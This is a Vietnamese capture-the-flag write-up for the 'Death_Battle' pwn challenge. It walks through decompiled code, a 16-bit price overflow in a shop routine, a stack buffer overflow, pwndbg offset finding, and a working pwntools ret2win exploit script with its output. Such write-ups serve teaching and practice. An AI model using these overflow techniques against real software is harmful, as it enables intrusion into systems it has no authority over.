# Death_Battle

### Date: 14/12/2026

---

**Challenge**: The crowd is roaring. Your story begins now.

**Author**: Zac

---

Như thường lệ, một file tar `death_battle.tar`, `tar -xf` ta được một ELF `arena`.

Điều quan trọng nhất trong pwn là cho nó permission (qua `chmod`) và `checksec` để xem có thể tấn công theo cách nào.

```sh
$ chmod 777 ./arena
$ checksec ./arena
[*] '/home/redlotus/wannagame/deathbattle/arena'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
```

Interesting, ta thấy được:
- `amd64`: address là 8 bytes, stack-alignment là 16 bytes.
- `Partial RELRO (Relocation Read-Only)`: Kiểm soát các address trong `GOT` (Global Offset Table, chứa addresses đến các functions) có được viết lên không, partial nghĩa là `.got.plt` có thể được viết lại.
- `No canary found`: Giá trị random được đặt gần `RIP` (return address) để kiểm tra có bị buffer overflow không, không có canary là không có lớp bảo vệ này.
- `NX (No-Execute) enabled`: chặn việc chạy shellcode trong memory (NOPsled + shellcode in the big 26 🥀).
- `No PIE (Position Independent Executable)`: nghĩa là addresses của các hàm là cố định (**Very important!!!**)
- `Not Stripped`: tên của gần như tất cả các symbols, functions và variables đều giữ nguyên.

Có được những thông tin đó sẽ giúp ta định hình được hướng tấn công sau khi phân tích mã nguồn, giờ vào `ghidra`.

```c
undefined8 main(void)

{
  uint local_18; <------------ // THÔNG_TIN_NGƯỜI_CHƠI
  undefined2 local_14;
  undefined2 local_12;
  undefined8 *local_10;
  
  setvbuf(stdin,(char *)0x0,2,0);
  setvbuf(stdout,(char *)0x0,2,0);
  local_18 = 0;
  local_14 = 0;
  local_12 = 0;
  puts("========================================");
  puts("          DEATH BATTLE          ");
  puts("========================================");
  puts("Defeat two opponents, claim your reward, and enter the archive.");
  local_10 = (undefined8 *)choose_hero();
  tournament((int *)&local_18,local_10);
  seal_shop(&local_18);
  archive((long)&local_18);
  puts("The tournament is over.");
  return 0;
}
```

Khi xem qua phần `choose_hero` và `tournament`, ta thấy chúng không có gì đặc sắc lắm (do không có bug gì để tấn công). Nó chủ yếu chỉ để game hoạt động thôi.

Có cái `tournament` luôn cho người chơi **5000 gold** sau khi hoàn thành và trong `tournament` có phần trong hàm `battle` khá là thú vị...

```c
void battle(long param_1,undefined8 *param_2,undefined8 param_3,uint param_4,int param_5)
{
  int iVar1;
  uint local_34;
  int local_10;
  uint local_c;
  
  local_c = *(uint *)(param_2 + 1);
  printf("\n=== BATTLE %u: %s ===\n",(ulong)(*(ushort *)(param_1 + 6) + 1),param_3);
  local_34 = param_4;
LAB_00401423:
  do {
    if ((int)local_34 < 1) {
      *(short *)(param_1 + 6) = *(short *)(param_1 + 6) + 1; <------------------------ // See!!!!
                      ^
                      |
/*    biến này tăng 1 sau khi chiến thắng 1 trận,
      vì có 2 trận nên nó luôn bằng 2.
      => THÔNG_TIN_NGƯỜI_CHƠI.SỐ_QUÁI_GIẾT = 2      */

      // Anything below here is useless
                      |
                      v
      printf("%s has been defeated.\n",param_3);
      return;
    }
    printf("%s HP: %d | %s HP: %d\n",*param_2,(ulong)local_c,param_3,(ulong)local_34);
    puts("1) Attack");
    puts("2) Defend");
    printf("> ");
    fflush(stdout);
    iVar1 = __isoc99_scanf(&DAT_004020f2,&local_10);
    if (iVar1 != 1) {
                    /* WARNING: Subroutine does not return */
      exit(0);
    }
    if (local_10 == 1) {
      local_34 = local_34 - *(int *)((long)param_2 + 0xc);
      if (0 < (int)local_34) {
        local_c = local_c - param_5;
      }
      puts("You attack!");
    }
    else {
      if (local_10 != 2) {
        puts("The monster keeps its distance.");
        goto LAB_00401423;
      }
      local_c = local_c - param_5 / 3;
      puts("You defend and wait for an opening.");
    }
    if ((int)local_c < 1) {
      puts("You have been defeated.");
                    /* WARNING: Subroutine does not return */
      exit(0);
    }
  } while( true );
}
```

Đi tiếp đến `seal_shop`.

```c
void seal_shop(uint *param_1)

{
  bool bVar1;
  int iVar2;
  undefined7 extraout_var;
  uint local_14;
  undefined8 local_10;
  
  local_10 = 0;
  puts("\n=== STEWARD\'S SHOP ===");
  printf("Gold: %u | Seals: %u\n",(ulong)*param_1,(ulong)(ushort)param_1[1]);
  puts("The steward offers tournament seals.");
  puts("How many seals do you want to purchase? (1-40)");
  printf("> ");
  fflush(stdout);
  iVar2 = __isoc99_scanf(&DAT_004020f2,&local_14);
  if (iVar2 != 1) {
                    /* WARNING: Subroutine does not return */
    exit(0);
  }
  if ((local_14 == 0) || (0x28 < local_14)) { <----------------------- // Phải chọn 1 <= seal <= 40
    puts("The steward refuses that quantity.");
  }
  else {
    record_order((undefined2 *)&local_10,(long)param_1,(short)local_14); <--- // record_order(THÔNG_TIN_MUA_BÁN, THÔNG_TIN_NGƯỜI_CHƠI, SỐ_SEAL_MUỐN_MUA)
    bVar1 = settle_order(param_1,(long)&local_10); <------------------------- // settle_order(THÔNG_TIN_NGƯỜI_CHƠI, THÔNG_TIN_MUA_BÁN)
    if ((int)CONCAT71(extraout_var,bVar1) == 0) {
                          ^
                          |
      /*  Really stupid way to do a bool check,
          nó ghép 0000000 với 1 biến bool để xem 
          là 00000000 (false) hay 00000001 (true)   
          wtf ghidra                                */
      puts("You do not have enough gold.");
    }
    else {
      puts("The steward stamps your order and hands over the seals.");
    }
  }
  return;
}
```

Ta xem qua `record_order`

```c
void record_order(undefined2 *param_1,long param_2,short param_3)
                                ^             ^             ^
                                |             |             |
                    /* THÔNG_TIN_MUA_BÁN */   |             |
                                /* THÔNG_TIN_NGƯỜI_CHƠI */  |
                                                  /* SỐ_SEAL_MUỐN_MUA */
{
  int iVar1;
                                                                 // Hàm market_rate chỉ là SỐ_QUÁI_GIẾT * 900 + 0x4b0
  iVar1 = market_rate(param_2); <------------------------------- // mà SỐ_QUÁI_GIẾT như mình đã chứng minh trên luôn bằng 2
                                                                 // => iVar1 = 2 * 900 + 1200 = 3000

  *param_1 = 0x31; <-------------------------------------------- // THÔNG_TIN_MUA_BÁN.BULLSHIT1 = 49, không biết cái này để làm gì
  param_1[1] = param_3; <--------------------------------------- // THÔNG_TIN_MUA_BÁN.SEAL = SỐ_SEAL_MUỐN_MUA
  param_1[2] = (short)iVar1 * param_3; <------------------------ // THÔNG_TIN_MUA_BÁN.GIÁ_SEAL = 3000 * SỐ_SEAL_MUỐN_MUA
  param_1[3] = *(short *)(param_2 + 6) * 0x101 + param_3; <----- // THÔNG_TIN_MUA_BÁN.BULLSHIT2 = 2 * 257 + SỐ_SEAL_MUỐN_MUA, useless?
                                ^
                                |
            // THÔNG_TIN_NGƯỜI_CHƠI.SỐ_QUÁI_GIẾT
  return;
}
```

Đến hàm `settle_order` thì ta mới thấy có bug.

```c
bool settle_order(uint *param_1,long param_2)
                          ^             ^
                          |             |
            /* THÔNG_TIN_NGƯỜI_CHƠI */  |
                            /* THÔNG_TIN_MUA_BÁN */
{
  bool bVar1;
  
  bVar1 = (uint)*(ushort *)(param_2 + 4) <= *param_1;
                                          ^
                                          |
        /*    THÔNG_TIN_MUA_BÁN.GIÁ_SEAL <= THÔNG_TIN_NGƯỜI_CHƠI.GOLD
          <=> 3000 * SỐ_SEAL_MUỐN_MUA    <= 5000                      */          
  if (bVar1) { <--------------------------------------------------------------- // Cần true để activate mấy cái dưới đây
    *param_1 = *param_1 - (uint)*(ushort *)(param_2 + 4); <-------------------- // THÔNG_TIN_NGƯỜI_CHƠI.GOLD = gold còn lại sau khi mua
    *(short *)(param_1 + 1) = (short)param_1[1] + *(short *)(param_2 + 2); <--- // THÔNG_TIN_NGƯỜI_CHƠI.SEAL = THÔNG_TIN_MUA_BÁN.SEAL = SỐ_SEAL_MUỐN_MUA
  }

  return bVar1;
}
```

Do you see it?!?! Cái bug ở ngay trong `settle_order`! `ushort` chỉ có 16 bits, tối đa từ [0, 65535], mà khi một số `usigned` bị overflow thì nó sẽ quay về 0.

Vì vậy ta chỉ cần tìm `(SỐ_SEAL_MUỐN_MUA * 3000) MOD 65536 <= 5000`.

Nhưng mà cần bao nhiều seal cơ á? Ngay trong function `archive` cuối cùng.

```c
void archive(long param_1)

{
  undefined1 local_58 [76];
  int local_c;
  
  puts("\n=== THE CHAMPION\'S ARCHIVE ===");
  printf("Seals: %u / 20\n",(ulong)*(ushort *)(param_1 + 4));
  if (*(ushort *)(param_1 + 4) < 0x14) { <------------- // Tối thiểu 20 seals
    puts("The archive remains sealed.");
  }
  else {
    puts("The archive opens.");
    puts("Write your champion\'s inscription:");
    fflush(stdout);
    do {
      local_c = getchar();
      if (local_c == 10) break;
    } while (local_c != -1);
    fread(local_58,1,0x68,stdin); <------------------- // local_58[76] mà nhận 104 bytes là thấy bị buffer overflow rồi.
    puts("Your inscription has been recorded.");
  }
  return;
}
```

Với `SỐ_SEAL_MUỐN_MUA = 22` thì `(SỐ_SEAL_MUỐN_MUA * 3000) MOD 65536 == 464 <= 5000` và cũng đủ số seals tối thiểu.

Đồng thời trong `ghidra` ta cũng thấy một hàm vô cùng trùng hợp với mong muốn của chúng ta (how surprising!!!)

![woawwww](./woawi.png)

Giờ `pwntools` overflow `ret2win` để lấy flag thôi.

Nhưng trước hết ta xem cần bao nhiêu padding để bắt đầu overflow.

```sh
$ pwndbg ./arena

...

=== THE CHAMPION'S ARCHIVE ===
Seals: 22 / 20
The archive opens.
Write your champion's inscription:
^C
Program received signal SIGINT, Interrupt.
__internal_syscall_cancel (a1=<optimized out>, a2=<optimized out>, a3=<optimized out>, a4=a4@entry=0x0,
    a5=a5@entry=0x0, a6=a6@entry=0x0, nr=0x0) at ./nptl/cancellation.c:44
⚠️ warning: Source file is more recent than executable.
44            return result;
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA

...

────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> cyclic 200 <------------------- # Tạo cyclic
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab
pwndbg> c
Continuing.
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpaabqaabraabsaabtaabuaabvaabwaabxaabyaab
Your inscription has been recorded.

Program received signal SIGSEGV, Segmentation fault.
0x0000000000401789 in archive ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA

...

───────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────
00:0000│ rsp 0x7fffffffd958 ◂— 'waaaxaaayaaazaab@ @' <-------------------------------- # Overflowed right here!!
01:0008│     0x7fffffffd960 ◂— 'yaaazaab@ @'
02:0010│     0x7fffffffd968 —▸ 0x402040 (heroes) —▸ 0x402020 ◂— 'Sun Wukong'
03:0018│     0x7fffffffd970 —▸ 0x7fffffffda98 —▸ 0x7fffffffdd84 ◂— '/home/redlotus/wannagame/deathbattle/arena'
04:0020│     0x7fffffffd978 —▸ 0x7ffff7dd7fba (__libc_start_call_main+122) ◂— mov edi, eax
05:0028│     0x7fffffffd980 —▸ 0x7fffffffda50 ◂— 0
06:0030│     0x7fffffffd988 —▸ 0x40178a (main) ◂— push rbp
07:0038│     0x7fffffffd990 ◂— 0x1f7fc6000
─────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────
 ► 0 0x401789           archive+175
   1 0x6161617861616177
   2 0x6261617a61616179
   3 0x402040           heroes
   4 0x7fffffffda98
   5 0x7ffff7dd7fba     __libc_start_call_main+122
   6 0x7ffff7dd80d7     __libc_start_main+135
   7 0x4010f1           _start+33
────────────────────────────────────────────────────[ LAST SIGNAL ]─────────────────────────────────────────────────────
Program received signal SIGSEGV (fault address: 0x0).
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────

...

pwndbg> cyclic -l waaaxaaayaaazaab <------------------- # Check cyclic
Finding cyclic pattern of 4 bytes: b'waaa' (hex: 0x77616161)
Found at offset 88
```

Ok 88 random bytes. Giờ test thử thôi.

```py
from pwn import *

e = ELF("./arena")
io = process(e.path)

win = p64(e.symbols['win'])
payload = b'A' * 88 + win

# Phần này để chơi qua game
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')

# Mua seals
io.sendlineafter(b'> ', b'22')

# W
io.sendline(payload)

io.interactive()
```

```sh
$ python3 p.py
[*] '/home/redlotus/wannagame/deathbattle/arena'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
[*] Loaded 5 cached gadgets for './arena'
[+] Starting local process '/home/redlotus/wannagame/deathbattle/arena': pid 143568
[*] Switching to interactive mode
The steward stamps your order and hands over the seals.

=== THE CHAMPION'S ARCHIVE ===
Seals: 22 / 20
The archive opens.
Write your champion's inscription:
$  
```

Huh? Stuck?

Hmm...

...

...

...

OH WAIT. Ở phía trên mình đã có nhắc đến việc `amd64` có stack-alignment là 16 bytes, trong khi đó address của `win` chỉ có 8 bytes.

Chúng ta chỉ đơn giản thêm 1 cái `ret` (8 bytes) vào là xong.

```py
from pwn import *

e = ELF("./arena")
r = ROP(e)
io = process(e.path)

win = p64(e.symbols['win'])
ret = p64(r.ret.address)
payload = b'A' * 88 + ret + win

# Phần này để chơi qua game
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'> ', b'1')

# Mua seals
io.sendlineafter(b'> ', b'22')

# W
io.sendline(payload)

io.interactive()
```

```sh
$ python3 p.py
[*] '/home/redlotus/wannagame/deathbattle/arena'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No
[*] Loaded 5 cached gadgets for './arena'
[+] Starting local process '/home/redlotus/wannagame/deathbattle/arena': pid 144693
[*] Switching to interactive mode
The steward stamps your order and hands over the seals.

=== THE CHAMPION'S ARCHIVE ===
Seals: 22 / 20
The archive opens.
Write your champion's inscription:
Your inscription has been recorded.

[+] The champion's seal has been accepted.
[+] Welcome to the hidden arena.
$  
```

Let's gooo, giờ ta chỉ cần thay `io = remote(HOST, PORT)` nữa thôi là lấy được flag rồi. Cái `HOST` và `PORT` này thì tùy người nên mình sẽ ngừng ở đây.

Flag: `W1{th3_l4st_ch4mp10n_st4nds}`

### Note

Nhớ `cd ..` vài lần vì flag không có trong directory hiện tại.

### Trivia

Bài đầu tiên mình làm, và dành 4 tiếng for nothing...

Lúc đó mình thấy do nó phải >= 20 nên mình cứ ghi 20 vào, haizz, nếu lúc đó kỹ hơn chút thì có khi ngon rồi...

Với lại lúc mình làm lại mình cũng không thấy cái bug với `ushort` đâu :))). Mình thật ra bruteforce bằng cách thử từng số từ 20 -> 40 để xem có được cái nào không, sau đó thấy được nên mới nhìn kỹ lại mấy cái này.